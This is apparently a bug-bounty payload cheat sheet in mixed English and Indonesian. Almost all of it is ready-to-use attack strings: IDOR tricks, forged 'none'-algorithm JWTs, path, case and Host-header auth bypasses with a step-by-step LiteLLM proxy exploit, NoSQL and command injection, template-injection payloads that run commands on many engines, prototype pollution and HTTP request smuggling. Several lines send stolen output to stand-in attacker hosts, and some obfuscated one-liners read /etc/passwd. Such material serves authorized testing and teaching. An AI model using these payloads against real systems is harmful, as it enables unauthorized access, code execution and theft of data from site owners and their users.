## IDOR / AUTH BYPASS PAYLOADS

### Horizontal Privilege Escalation
```bash
# Change numeric ID
GET /api/user/123/profile → GET /api/user/124/profile

# Change UUID (find victim UUID via other endpoints)
GET /api/profile/a1b2c3d4-... → GET /api/profile/e5f6g7h8-...

# HTTP method swap
PUT /api/user/123 (protected) → DELETE /api/user/123 (not protected)

# Old API version
GET /v2/users/123 (protected) → GET /v1/users/123 (not protected)

# Add parameter
GET /api/orders → GET /api/orders?user_id=456
```

### Vertical Privilege Escalation
```bash
# Parameter pollution
POST /api/user/update
{"role": "admin"}
{"isAdmin": true}
{"admin": 1}

# Hidden fields
<input type="hidden" name="admin" value="true">
# Change in Burp before sending

# GraphQL introspection → find admin mutations
{"query": "{ __schema { types { name fields { name } } } }"}
```

---

## AUTHENTICATION BYPASS PAYLOADS

### JWT Attacks
```bash
# None algorithm
# Decode JWT, change alg to "none", remove signature
import base64, json
header = base64.b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).decode().rstrip('=')
payload = base64.b64encode(json.dumps({"sub":"1","role":"admin"}).encode()).decode().rstrip('=')
token = f"{header}.{payload}."

# Secret bruteforce
hashcat -a 0 -m 16500 jwt.txt ~/wordlists/rockyou.txt
```

> **Non-JWT encrypted session cookies / ViewState / opaque auth blobs?** If decoded length is a multiple of 8 or 16 and a 1-byte flip returns HTTP 500, test for CBC padding oracle — see web2-vuln-classes **Padding Oracle & Crypto Misuse** for PadBuster recipe and ViewState-to-RCE chain.

### OAuth Attacks
```bash
# Missing PKCE test
GET /oauth2/auth?response_type=code&client_id=X&redirect_uri=Y&scope=Z
# No code_challenge → check if 302 (not error) = PKCE not enforced

# State parameter check
GET /oauth2/auth?response_type=code&client_id=X&redirect_uri=Y&scope=Z
# Missing/static state parameter = CSRF on OAuth = account linkage attack
```

### OTP / Email Normalization (rate-limit bypass, 2026)
```text
victim(1)@example.com      # () comment, ignored by lookup
victim(x9)@example.com     # () comment, ignored
victim+1@example.com       # plus tag, ignored
v.i.c.t.i.m@example.com    # dots, ignored (Gmail)
VICTIM@example.com         # case, ignored
```
Rate limiter counts the raw string; lookup normalizes to the same account.
Each variant can give a fresh quota. Bounded — prove separate counter, not
mass brute-force. Detail: `hunt-parser-bypass` §4.

### Static-Extension & Dot-Segment Bypass (2026)

```http
# Control — protected
GET /UserInfo.aspx?refID=1        → 401

# Bypass — static suffix
GET /UserInfo.aspx?refID=1/.css   → 200 + mass PII
GET /UserInfo.aspx?refID=1/.js    → 200
GET /UserInfo.aspx?refID=1;.css   → 200
GET /UserInfo.aspx?refID=1%2e.css → 200

# Dot-segment traversal
GET /.&./.&./.&./etc/passwd       → 200
GET /../../../../etc/passwd       → 400 (control)
```

Verdict: `200 + data` berbeda baseline = HIT; `200` error/login = status-code
bug; `401→404/405` = peta. Detail: `hunt-parser-bypass` §1–2.

### Path Case & Double-Slash Auth-Bypass (filter vs router disagreement — pola vendor MDM)

**Root cause:** auth middleware/IAM filter dan router (atau SPA fallback/rewrite) membaca path
with normalization/case rules berbeda. Filter menolak `/api/v1/devices` (401) tetapi
`/API/v1/devices`, `//api/v1/devices`, `//admin`, `//anything` ditangani layer lain.

```http
# 1. Kontrol: path normal → 401/403 (route ada, protected)
GET /api/v1/devices            → 401 IAM0002

# 2. Case tamper per segmen (filter case-sensitive, router/backend tidak)
GET /API/v1/devices            → uji semua kombinasi: /Api, /API, /api/V1, /api/v1/DEVICES
GET /API/V1/DEVICES            → full-upper

# 3. Double-slash prefix (jatuh ke fallback/rewrite berbeda layer)
GET //api/v1/devices           → prefix // di segmen pertama
GET //admin/                   → idem untuk path terproteksi
GET /api//v1/devices           → double-slash di tengah
GET /api/v1//devices           → trailing segment
GET //anything                 → pemetaan catch-all

# 4. Dot/semicolon (komplementer, lihat §0I-2 kategori 1)
GET /./api/v1/devices          → /./ prefix
GET /api;/../v1/devices        → semicolon collapse
```

**Aturan pembaca (wajib, pola nyata vendor MDM 2026-11):**

- `401 → 200 + data server` = **HIT auth bypass**.
- `401 → 200 shell/error-page/status-code-bug` (mis. MDM: `//admin/` = 200 3509B halaman
  "Sorry, we are unable to process", `/API/v1/devices` = 200 halaman login Accounts) =
  **bukan bypass** — catat sebagai status-code bug/anomali routing, bukan temuan akses.
- `401 → 302 halaman login + query params refleksi path asli` = potensi refleksi JS
  terpisah (uji XSS di path/param yang ter-embed), bukan bypass authz.
- Selalu bandingkan body 200 vs halaman error/default sebelum klaim; simpan body.

### Host-Header Path-Collapse Auth Bypass (FastAPI/Starlette `request.url.path` — CVE-2026-49468 pattern)

**Victim sink:** auth middleware/proxy yang menentukan route publik-vs-terlindung dari `request.url.path` (direkonstruksi dari header `Host`) alih-alih dari ASGI `scope["path"]`. Dengan `Host` yang memuat `?`/`#`/path-ekstra, Starlette `urlsplit().path` kolaps ke `/` (dianggap route publik) sementara router tetap men-dispatch path asli dari scope → **seluruh route terproteksi terbuka tanpa auth**.

**Konteks ketemu (real):** gateways AI/proxy LLM — LiteLLM `auth_utils.py::get_request_route()`, CVE-2026-49468, fixed v1.84.0 (ganti ke `scope["path"]`). CVSS 9.5. WAF (F5 ASM) tetap meneruskan Host bersuffix selama hostname-nya valid.

**Deteksi (control→exploit):**
```bash
# 1. Kontrol: path terlindung, Host normal → harus 401/403 (bukan 200)
curl -sk -H "Host: target.com"                 -o /dev/null -w "%{http_code}\n" https://target.com/v1/models        # 401

# 2. Exploit: Host + query-string → judul kolaps ke /
curl -sk -H "Host: target.com/?x=1"            "https://target.com/v1/models"                                          # 200 + data

# 3. Varasi Host lain yang WAJIB dicoba (kolaps path atau setara):
#    target.com/            (trailing slash)
#    target.com//           (double slash)
#    target.com#x           (fragment)
#    target.com%2f          (encoded slash)
#    target.com/?x=1        ← paling andal (query-string di Host)
```

**Aturan pembaca:** `402/403` → `200`/`405`/`400`-business (bukan lagi `401`) padahal path sama = **HIT auth bypass**. Jangan sepotong `405`/`400` diartikan "dead" — itu bukti request menembus auth gate sampai ke router. PoC wajib sertakan pasangan kontrol (`Host` normal → 401) + exploit, dan jalan buntu kalau `Host` evil (mis. `evil.example.com`) ditolak proxy = bukti batas F5 (Host-url parsing vs hostname validation terjadi di layer beda).

**Impact yang bisa diklaim setelah tembus (bounded, jangan eksekusi write):**
- `GET /model/info`, `/get/config/callbacks`, `/health` → internal K8s/nama service, IP internal, konfig SMTP/alert.
- `POST /v1/chat/completions` body kosong → 400 "Invalid model" BUKAN 401 = proxy LLM bebas dipakai (resource abuse) tanpa kunci.
- Jika DB connected: `/key/generate`, `/model/new`, `/config/update` dsb = pilihan key/model/config sendiri → sustained access / SSRF / exfil. Jika DB `500 Database not connected` → tulis jalan buntu sementara, klaim read + penggunaan proxy.

**Cara cek patch lain pakai pola sama:** FastAPI/Starlette app apa pun yang punya auth middleware menghitung route dari `request.url`; kebalikan `Host: <host>` aja nilainya dikoreksi router — bedakan di `scope["path"]`.

---

## NOSQL INJECTION PAYLOADS (MongoDB)

### Operator Injection (JSON body)
```json
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}
{"username": "admin", "password": {"$gt": ""}}
{"$where": "this.username == 'admin'"}
{"username": {"$in": ["admin", "root", "administrator"]}}
```

### GET Parameter Injection
```bash
# URL parameter injection
/login?username[$ne]=null&password[$ne]=null
/login?username[$regex]=.*&password[$regex]=.*
/login?username=admin&password[$gt]=

# MongoDB operator reference:
# $ne = not equal (bypass: value != null = any value matches)
# $gt = greater than (bypass: "" < any string)
# $regex = regex match (bypass: .* = anything)
# $where = JS expression (RCE potential on older MongoDB)
```

### Auth Bypass One-Liners
```bash
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}'

# URL-encoded for GET forms:
# username%5B%24ne%5D=null&password%5B%24ne%5D=null
```

---

## COMMAND INJECTION PAYLOADS

### Basic Detection
```bash
; id
| id
` id `
$(id)
&& id
|| id
; sleep 5
| sleep 5
$(sleep 5)
`sleep 5`
```

### Blind OOB (out-of-band confirmation)
```bash
; curl https://attacker.burpcollaborator.net
; nslookup attacker.burpcollaborator.net
$(nslookup attacker.burpcollaborator.net)
`ping -c 1 attacker.burpcollaborator.net`
; wget https://attacker.com/$(id|base64)
```

### Bypass Techniques
```bash
# Bypass space filter
;{cat,/etc/passwd}
;cat${IFS}/etc/passwd
;cat$IFS/etc/passwd
;IFS=,;cat,/etc/passwd

# Bypass keyword filter (cat, id blocked)
# Obfuscate with quotes
;c'a't /etc/passwd
;c"a"t /etc/passwd
;$(printf '\x63\x61\x74') /etc/passwd

# Bypass via env
;$BASH -c 'id'
;${IFS}id

# Windows-specific
& dir
| type C:\Windows\win.ini
& ping -n 1 attacker.com

# WAF obfuscation — backslash + $IFS + hex + wildcard (2026)
e\c\h\o$IFS-e$IFS'\x63\x61\x74\x20\x2F\x65\x74\x63\x2F\x70\x61\x73\x73\x77\x64'|/???/\b**\h
# → echo -e 'cat /etc/passwd' | /bin/bash
# Variants: c'a't, c\at, /???/c?t, ${IFS}, $'\x20', {cat,/etc/passwd}
```

### Context-Specific (filename injection)
```bash
# File upload filenames
test.jpg; id
test$(id).jpg
test`id`.jpg
../test.jpg
../../../../../../etc/passwd
```

---

## SSTI DETECTION PAYLOADS (All Engines)

### Universal Probe (send all, observe which evaluate)
```
${{<%[%'"}}%\   ← polyglot (parser error/eval)
{{7*7}}        → 49 = Jinja2 (Python) or Twig (PHP)
{{7*'7'}}      → 7777777 = Jinja2 (not Twig); 49 = Twig (numeric coercion)
${7*7}         → 49 = Freemarker / Velocity / Thymeleaf / Smarty / Mako
<%= 7*7 %>     → 49 = ERB (Ruby) or EJS (Node.js)
#{7*7}         → 49 = Mako / Ruby Slim / Pug
*{7*7}         → 49 = Spring Thymeleaf
```

### RCE Payloads by Engine

**Jinja2 (Python/Flask):**
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0].strip()}}
```

**Django (Python) — jangan tertukar dengan Jinja2:**
```django
{{ 6|add:7 }}                 → 13
{% if 1 %}YES{% endif %}      → YES
{{ form.renderer.engine.engine.dirs.0.iterdir.gi_frame.f_globals.sys.modules }}
```
Django tidak mendukung `*`; pakai `|add`. Rantai context (Path → sys.modules →
gc → eval) ada di `hunt-python-web` §3.

**Twig (PHP/Symfony):**
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
```

**Freemarker (Java):**
```
${"freemarker.template.utility.Execute"?new()("id")}
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
```

**ERB (Ruby on Rails):**
```ruby
<%= `id` %>
<%= system("id") %>
<%= IO.popen('id').read %>
```

**Spring Thymeleaf:**
```java
${T(java.lang.Runtime).getRuntime().exec('id')}
__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
```

**EJS (Node.js):**
```javascript
<%= process.mainModule.require('child_process').execSync('id') %>
```

### Jinja2 Sandbox / WAF Bypass (2026)
```jinja
{{cycler|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f')['os']['popen']('id')|attr('read')()}}
```
Atau pindahkan string terlarang ke query param:
`?c=__init__` + `{{cycler|attr(request.args.c)}}` → 200 OK `uid=33(www-data)`.
Teknik lain: `|attr`, hex/unicode escapes, string concat, `lipsum.__globals__`,
`cycler`, `joiner`, `namespace`, `request`. Detail: `hunt-ssti`.

### Where to Test
```
Name/bio/username fields, email subject templates, invoice/PDF generators,
URL path parameters reflected in page, error messages, search query reflections,
HTTP headers that appear in rendered responses, notification templates
```

---

## PROTOTYPE POLLUTION PAYLOADS

### Server-side polyglot (2026, @BRuteLogic)
```json
{"__proto__":{"path":"/brutepp","brutepp":"brutepp","isAdmin":true,"role":"admin"},"constructor":{"prototype":{"path":"/brutepp","brutepp":"brutepp","isAdmin":true,"role":"admin"}}}
```

### Cara konfirmasi (zero false positive)
- `path` → pollutes cookie `Path`; `Set-Cookie: ...; Path=/brutepp` = bukti kuat.
- `brutepp` → junk key muncul di response/`for..in`/render = confirmed.
- `__proto__` + `constructor.prototype` → dua jalur tulis; filter biasanya
  hanya memblokir satu.
- `isAdmin`/`role` → endpoint gated flip dari public ke admin.
- `sessions[token]` → prototype lookup bisa memalsukan session.

### Varian
```text
?__proto__[isAdmin]=true
?constructor[prototype][role]=admin
application/x-www-form-urlencoded dengan key yang sama
```
Root: `merge(config, req.body)` deep-merge; CVE-2019-7609 Kibana (CVSS 10).
Detail: `hunt-parser-bypass` §5, `hunt-nodejs` Phase 2–3.

---

## HTTP SMUGGLING PAYLOADS

### CL.TE — Content-Length front-end, Transfer-Encoding back-end
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

### TE.CL — Transfer-Encoding front-end, Content-Length back-end
```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 3

8
SMUGGLED
0


```

### TE Case-Sensitivity (h3/Nuxt CVE-2026-23527)

```http
# Case-insensitive comparison is mandatory; h3 used .includes("chunked")
Transfer-Encoding: ChunKed
Transfer-Encoding: Chunked
Transfer-Encoding: CHUNKED
Transfer-Encoding: chunKed
```

Oracle: omit the terminating `0\r\n\r\n`. A correct server waits (hang);
a case-bug server responds 200 immediately and leaves the body to be parsed
as the next request.

### TE.TE — Both support Transfer-Encoding, obfuscate to disable one
```http
# Obfuscate the TE header so one layer ignores it
Transfer-Encoding: xchunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: x

Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
X: X[\n]Transfer-Encoding: chunked
Transfer-Encoding
: chunked
```

### H2.CL — HTTP/2 front-end with Content-Length injection
```
# In Burp Repeater, switch to HTTP/2
# Add Content-Length header manually (not auto-set by HTTP/2)
# Front-end ignores CL (HTTP/2 uses :content-length pseudo-header)
# Back-end uses CL → desync
```

### Detection (Burp)
```
1. Install HTTP Request Smuggler extension
2. Right-click request → Extensions → HTTP Request Smuggler → Smuggle probe
3. All four probe types automatically sent
4. ~10-second timeout on CL.TE probe = back-end waiting = CONFIRMED
```

### Impact Chain
```
Basic desync          → Capture victim's next request → Read their auth token
+ Admin user traffic  → Access admin as victim
+ Cache poisoning     → Stored XSS at scale for all users
```

---
